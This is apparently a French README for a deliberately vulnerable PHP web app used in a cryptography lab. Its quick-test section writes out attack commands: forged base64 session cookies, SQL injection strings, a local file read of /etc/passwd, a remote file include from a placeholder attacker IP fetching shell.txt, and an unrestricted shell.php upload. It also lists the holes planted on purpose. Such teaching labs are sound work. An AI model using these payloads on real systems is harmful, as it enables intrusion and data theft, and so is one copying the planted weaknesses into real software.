# TP - Application Web Vulnérable

Application web volontairement vulnérable (HTTP, Telnet, SQLite) pour TP de cryptographie.

## Lancement

```bash
docker compose up -d --build   # build + démarrer
docker compose up -d           # démarrer
docker compose down            # arrêter
docker compose logs -f         # voir les logs
```

## Services

| Service | Port | Accès |
|---------|------|-------|
| HTTP    | 8080 | http://localhost:8080 |
| Telnet  | 23   | `telnet localhost 23` |

## Comptes

**Web** : `admin/admin`, `alice/password`, `bob/123456`, `user/user`
**Telnet** : `user:user`, `root:root`

## Tests rapides

```bash
# Page de login
curl http://localhost:8080/

# Telnet
telnet localhost 23

# Forger une session admin (cookie = base64(username))
curl -H "Cookie: SESSION=$(echo -n admin | base64)" http://localhost:8080/home.php

# Injection SQL dans le login
curl -X POST -d "username=' OR 1=1 --&password=x" http://localhost:8080/index.php

# Inspecter la base SQLite
sqlite3 data/app.db "SELECT * FROM users;"

# LFI : lire /etc/passwd du conteneur
curl "http://localhost:8080/home.php?page=/etc/passwd" -H "Cookie: SESSION=YWRtaW4="

# RFI : inclure un fichier distant (allow_url_include = On)
curl "http://localhost:8080/home.php?page=http://IP_ATTAQUANT:8000/shell.txt" -H "Cookie: SESSION=YWRtaW4="

# Upload (aucune restriction : .php accepté, stocké en base)
curl -X POST -F "fichier=@shell.php" -H "Cookie: SESSION=YWRtaW4=" http://localhost:8080/upload.php

# Injection SQL sur download
curl "http://localhost:8080/download.php?id=1 OR 1=1" -H "Cookie: SESSION=YWRtaW4="
```

## Vulnérabilités présentes

- HTTP en clair (pas de HTTPS)
- Telnet en clair
- Mots de passe stockés en clair dans SQLite
- Sessions prévisibles : `SESSION = base64(username)`
- Injection SQL sur le formulaire de login et `download.php?id=`
- XSS stocké sur le forum
- **LFI/RFI** : `home.php?page=` avec `allow_url_fopen` et `allow_url_include = On` (PHP 7.4)
- **Upload sans restriction** : tout type de fichier accepté, contenu stocké en clair dans la table `files`, `download.php` sans contrôle d'accès
- `display_errors = On` (fuite d'infos)
